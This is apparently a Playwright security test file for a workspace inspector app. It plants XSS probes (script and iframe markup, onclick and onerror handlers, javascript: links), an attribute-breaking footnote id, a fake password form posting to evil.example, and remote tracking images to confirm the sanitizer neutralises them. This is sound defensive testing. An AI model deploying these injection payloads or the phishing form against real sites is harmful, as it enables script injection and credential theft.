import { mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import http from "node:http";
import type { AddressInfo } from "node:net";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { expect, test, type Page } from "@playwright/test";

const here = path.dirname(fileURLToPath(import.meta.url));
const fixture = (): string => (JSON.parse(readFileSync(path.join(here, ".fixture.json"), "utf8")) as { root: string }).root;

/**
 * What an agent (or a synced clone, or a member) writes into the workspace is shown in the inspector's own page,
 * and a script there can do everything the person can — approve an agent's request included. So markup from a
 * file is only ever formatting: these tests plant markup that would run and look for its mark on `window`.
 */
const probe = (page: Page) => page.evaluate(() => (window as unknown as { __probe?: string }).__probe);

/** An image that fails to load, added after the page's own: once it has reported, the planted ones had their turn. */
const settled = (page: Page) =>
  page.evaluate(
    () =>
      new Promise<void>((done) => {
        const img = new Image();
        img.onerror = () => done();
        img.onload = () => done();
        img.src = `/api/no-such-image-${Date.now()}.png`;
      }),
  );

test.describe("markup from a file never runs in the inspector", () => {
  const NAME = "markup-probe";
  test.afterAll(() => rmSync(path.join(fixture(), "knowledge", NAME), { recursive: true, force: true }));

  test("a knowledge page shows the HTML in its markdown as plain formatting", async ({ page, request }) => {
    expect((await request.post("/api/knowledge", { data: { name: NAME } })).ok()).toBeTruthy();
    const body = [
      "# Probe",
      "",
      "plain <u>underlined</u> text",
      "",
      `<script src="data:text/javascript,window.__probe = 'script'"></script>`,
      "",
      `<iframe srcdoc="<script>parent.__probe = 'iframe'</script>"></iframe>`,
      "",
      `<span onclick="window.__probe = 'click'">click me</span>`,
      "",
      `<span style="position:fixed;inset:0;z-index:9999">cover</span>`,
      "",
      `<div style="position:fixed;inset:0;z-index:9999" class="fixed inset-0" id="root">cover too</div>`,
      "",
      `<a href="javascript:window.__probe = 'link'">a link</a>`,
      "",
      "| cell |",
      "| --- |",
      `| <span onclick="window.__probe = 'cell'">in a cell</span> |`,
      "",
    ].join("\n");
    const put = await request.post(`/api/knowledge/${NAME}/concept?id=probe`, {
      data: { id: "probe", content: `---\ntype: Note\ntitle: Probe\n---\n\n${body}` },
    });
    expect(put.ok()).toBeTruthy();

    await page.goto(`/#/knowledge/${NAME}/probe`);
    const doc = page.locator(".concept-doc .editor-content").first();
    await expect(doc).toBeVisible();
    // The page is shown as a document (not as source, which would hide the problem): harmless formatting still works.
    await expect(doc.locator("[class*='underline']")).toHaveText("underlined");
    await expect(doc).toContainText("click me");
    await settled(page);

    expect(await probe(page)).toBeUndefined();
    const live = page.locator(".concept-doc");
    await expect(live.locator("iframe, script, object, embed, form, style, link, meta, base")).toHaveCount(0);
    await expect(live.locator("[onerror], [onclick], [style*='fixed'], [id='root'], [class~='inset-0']")).toHaveCount(0);
    await expect(live.locator("a[href^='javascript']")).toHaveCount(0);
    // Nothing from the page covers the app.
    await live.getByText("click me").click();
    await live.getByText("in a cell").click();
    expect(await probe(page)).toBeUndefined();

    // The file itself is left as it was: opening a page never rewrites it.
    const file = readFileSync(path.join(fixture(), "knowledge", NAME, "probe.md"), "utf8");
    expect(file).toContain(`<iframe srcdoc="<script>parent.__probe = 'iframe'</script>"></iframe>`);
  });

  test("the PDF export keeps a footnote's name inside its attribute", async ({ page, request, context }) => {
    // The export page prints itself; nothing to print to here.
    await context.addInitScript(() => {
      window.print = () => {};
    });
    await request.post("/api/knowledge", { data: { name: NAME } });
    const id = `x" onmouseover="window.__probe='note'" data-x="`;
    const put = await request.post(`/api/knowledge/${NAME}/concept?id=notes`, {
      data: { id: "notes", content: `---\ntype: Note\ntitle: Notes\n---\n\n# Notes\n\nA claim[^${id}].\n\n[^${id}]: where it comes from\n` },
    });
    expect(put.ok()).toBeTruthy();

    await page.goto(`/#/knowledge/${NAME}/notes`);
    // Two of them once the page is open: the bundle's, then the page's own.
    await expect(page.locator(".concept-doc .editor-content").first()).toBeVisible();
    await expect(page.getByRole("button", { name: "export PDF" })).toHaveCount(2);
    const opened = page.waitForEvent("popup");
    await page.getByRole("button", { name: "export PDF" }).last().click();
    const sheet = await opened;
    const note = sheet.locator("ol.notes li");
    await expect(note).toHaveText("where it comes from");
    await expect(note).toHaveAttribute("id", `fn-${id}`);
    await expect(sheet.locator("[onmouseover]")).toHaveCount(0);
    await sheet.close();
  });

  /**
   * Markdown shown as it reads (a chat's answer, a file, a contact's notes, a task, a log) goes through one
   * sanitizer, web/src/safe-html.ts. No script runs by the sanitizer's defaults; what those leave is a message
   * that lays itself over the app, or asks for a password in a form of its own.
   */
  test("markdown shown as it reads cannot cover the app or ask for a password", async ({ page, request }) => {
    const notes = [
      "A note with **bold** text and `code`.",
      "",
      `<div style="position:fixed;inset:0;z-index:9999;background:#fff">styled cover</div>`,
      "",
      `<div class="fixed inset-0 z-50 bg-white" id="root">classed cover</div>`,
      "",
      `<form action="https://evil.example/collect"><label>Password <input type="password" name="pw"></label><button formaction="https://evil.example/x">Sign in again</button></form>`,
      "",
      `<style>body { display: none !important }</style>`,
      "",
      `<textarea name="t">typed</textarea> <select><option>one</option></select> <input type="text" value="field">`,
      "",
      "- [ ] a step",
      "- [x] a step done",
      "",
      "```js",
      "const a = 1;",
      "```",
      "",
    ].join("\n");
    expect((await request.put("/api/settings", { data: { contacts: { enabled: true } } })).ok()).toBeTruthy();
    const made = await request.post("/api/contacts", { data: { title: "Markup Probe", notes } });
    expect(made.ok()).toBeTruthy();
    const { slug } = (await made.json()) as { slug: string };
    const name = "markup-probe-file.md";
    const files = path.join(fixture(), "kraftwerk-data/files");
    mkdirSync(files, { recursive: true });
    writeFileSync(path.join(files, name), `# Probe file\n\n${notes}`);
    try {
      for (const open of [
        async () => {
          await page.goto(`/#/contacts/${slug}`);
          return page.locator(".md-body").filter({ hasText: "styled cover" }).first();
        },
        async () => {
          await page.goto(`/#/files/workspace?file=${name}`);
          return page.locator(".files-md").first();
        },
      ]) {
        const shown = await open();
        await expect(shown).toBeVisible();
        // The text is all there, as formatting: bold, code with its language, the task list's boxes.
        await expect(shown).toContainText("styled cover");
        await expect(shown).toContainText("classed cover");
        await expect(shown).toContainText("Sign in again");
        await expect(shown.locator("strong")).toHaveText("bold");
        await expect(shown.locator("code.language-js")).toContainText("const a = 1;");
        await expect(shown.locator("input[type='checkbox']")).toHaveCount(2);
        await expect(shown.locator("input[type='checkbox'][checked]")).toHaveCount(1);
        await expect(shown.locator("input:not([type='checkbox']), input:not([disabled])")).toHaveCount(0);
        await expect(shown.locator("form, button, textarea, select, style, dialog")).toHaveCount(0);
        await expect(shown.locator("[style], [id], [name], [formaction], [action]")).toHaveCount(0);
        await expect(shown.locator("[class]:not([class^='language-'])")).toHaveCount(0);
        // Nothing of it covers the app: the rail is still what is under the pointer where it stands.
        expect(await page.evaluate(() => getComputedStyle(document.body).display)).not.toBe("none");
        expect(await page.evaluate(() => document.querySelectorAll("#root").length)).toBe(1);
        const covered = await shown.evaluate((el) => Array.from(el.querySelectorAll("*")).filter((n) => getComputedStyle(n).position === "fixed").length);
        expect(covered).toBe(0);
        await settled(page);
        expect(await probe(page)).toBeUndefined();
      }
    } finally {
      rmSync(path.join(files, name), { force: true });
      await request.delete(`/api/contacts/${slug}`);
      await request.put("/api/settings", { data: { contacts: { enabled: false } } });
    }
  });

  /**
   * A picture from another site is a request to that site, sent when the text is merely read — with an address
   * the agent wrote: `![](https://elsewhere/p.png?what-it-just-read)`. Text shows such a picture when asked.
   */
  test("text asks before it loads a picture from another site, and nothing else in it fetches from there", async ({ page, request }) => {
    const hits: string[] = [];
    const PIXEL = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg==", "base64");
    // Another site, on this machine so the browser lets the page reach it: the inspector is at 127.0.0.1, this at localhost.
    const elsewhere = http.createServer((req, res) => {
      hits.push(req.url ?? "");
      res.writeHead(200, { "content-type": "image/png", "access-control-allow-origin": "*" });
      res.end(PIXEL);
    });
    await new Promise<void>((r) => elsewhere.listen(0, "127.0.0.1", r));
    const there = `http://localhost:${(elsewhere.address() as AddressInfo).port}`;
    const text = (tag: string) =>
      [
        "A note with pictures.",
        "",
        `![tracker](${there}/pixel.png?seen=${tag}-secret)`,
        "",
        `<img src="${there}/raw.png?${tag}" alt="raw" width="20">`,
        "",
        `[![badge](${there}/badge.png?${tag})](https://example.com/)`,
        "",
        `<video poster="${there}/poster.png?${tag}" src="${there}/film.mp4?${tag}"></video> <audio src="${there}/sound.mp3?${tag}"></audio>`,
        "",
        `<table background="${there}/bg.png?${tag}"><tr><td background="${there}/cell.png?${tag}">cell</td></tr></table>`,
        "",
        `<svg width="10" height="10"><image href="${there}/svg.png?${tag}" width="10" height="10"/></svg>`,
        "",
        "![own](/api/no-such-own-picture.png)",
        "",
        `![inline](data:image/png;base64,${PIXEL.toString("base64")})`,
        "",
      ].join("\n");
    expect((await request.put("/api/settings", { data: { contacts: { enabled: true } } })).ok()).toBeTruthy();
    const made = await request.post("/api/contacts", { data: { title: "Picture Probe", notes: text("contact") } });
    expect(made.ok()).toBeTruthy();
    const { slug } = (await made.json()) as { slug: string };
    const files = path.join(fixture(), "kraftwerk-data/files");
    mkdirSync(files, { recursive: true });
    writeFileSync(path.join(files, "picture-probe.md"), `# Pictures\n\n${text("file")}`);
    // The bundle may be there from the test above.
    await request.post("/api/knowledge", { data: { name: NAME } });
    expect((await request.post(`/api/knowledge/${NAME}/concept?id=pictures`, { data: { id: "pictures", content: `---\ntype: Note\ntitle: Pictures\n---\n\n# Pictures\n\n${text("page")}` } })).ok()).toBeTruthy();
    try {
      for (const [tag, open] of [
        ["contact", async () => (await page.goto(`/#/contacts/${slug}`), page.locator(".md-body").filter({ hasText: "A note with pictures." }).first())],
        ["file", async () => (await page.goto("/#/files/workspace?file=picture-probe.md"), page.locator(".files-md").first())],
      ] as const) {
        const shown = await open();
        await expect(shown).toBeVisible();
        const asks = shown.locator("button.remote-image");
        await expect(asks).toHaveCount(3);
        await expect(asks.nth(0)).toHaveText(`tracker — load picture from ${new URL(there).host}`);
        // The workspace's own pictures show as before.
        await expect(shown.locator("img")).toHaveCount(2);
        await settled(page);
        await page.waitForTimeout(300);
        expect(hits, `${tag}: nothing was asked of the other site`).toEqual([]);

        // Asked for: that one address is loaded, the others still wait.
        await asks.nth(0).click();
        await expect(shown.locator("img[alt='tracker']")).toBeVisible();
        await expect.poll(() => hits).toEqual([`/pixel.png?seen=${tag}-secret`]);
        // A picture that is a link: the click loads the picture and goes nowhere.
        const before = page.url();
        await shown.locator("a button.remote-image").click();
        await expect(shown.locator("a img[alt='badge']")).toBeVisible();
        expect(page.url()).toBe(before);
        await expect(shown.locator("button.remote-image")).toHaveCount(1);
        await expect.poll(() => hits.length).toBe(2);
        hits.length = 0;
      }
      // A knowledge page is shown by the editor: as a document or as its source, it asks the other site nothing either.
      const one = `---\ntype: Note\ntitle: One picture\n---\n\n# One picture\n\nBefore.\n\n![tracker](${there}/pixel.png?seen=page-secret)\n\nAfter.\n`;
      expect((await request.post(`/api/knowledge/${NAME}/concept?id=one-picture`, { data: { id: "one-picture", content: one } })).ok()).toBeTruthy();
      for (const id of ["pictures", "one-picture"]) {
        await page.goto(`/#/knowledge/${NAME}/${id}`);
        await expect(page.getByRole("heading", { level: 1, name: id === "pictures" ? "Pictures" : "One picture" }).first()).toBeVisible();
        await expect(page.getByRole("button", { name: "verify (human)" })).toBeVisible();
        await settled(page);
        await page.waitForTimeout(400);
        expect(hits, `knowledge page ${id}`).toEqual([]);
      }
    } finally {
      await new Promise((r) => elsewhere.close(r));
      rmSync(path.join(files, "picture-probe.md"), { force: true });
      await request.delete(`/api/contacts/${slug}`);
      await request.put("/api/settings", { data: { contacts: { enabled: false } } });
    }
  });

  test("a place's title is text on the map", async ({ page, request }) => {
    const title = `<img src="/api/no-such-c.png" onerror="window.__probe = 'map'">`;
    expect((await request.put("/api/settings", { data: { places: { enabled: true } } })).ok()).toBeTruthy();
    const made = await request.post("/api/places", { data: { title, lat: 47.05, lng: 8.3 } });
    expect(made.ok()).toBeTruthy();
    const { slug } = (await made.json()) as { slug: string };
    try {
      await page.goto(`/#/?kind=places&open=${encodeURIComponent(`places:${slug}`)}`);
      const map = page.getByRole("complementary", { name: "Preview" }).getByRole("region", { name: "map of the places" });
      // The open place's name stands on the map.
      await expect(map.locator(".leaflet-tooltip")).toHaveText(title);
      await expect(map.locator(".leaflet-tooltip img")).toHaveCount(0);
      await settled(page);
      expect(await probe(page)).toBeUndefined();
    } finally {
      await request.delete(`/api/places/${slug}`);
      await request.put("/api/settings", { data: { places: { enabled: false } } });
    }
  });
});
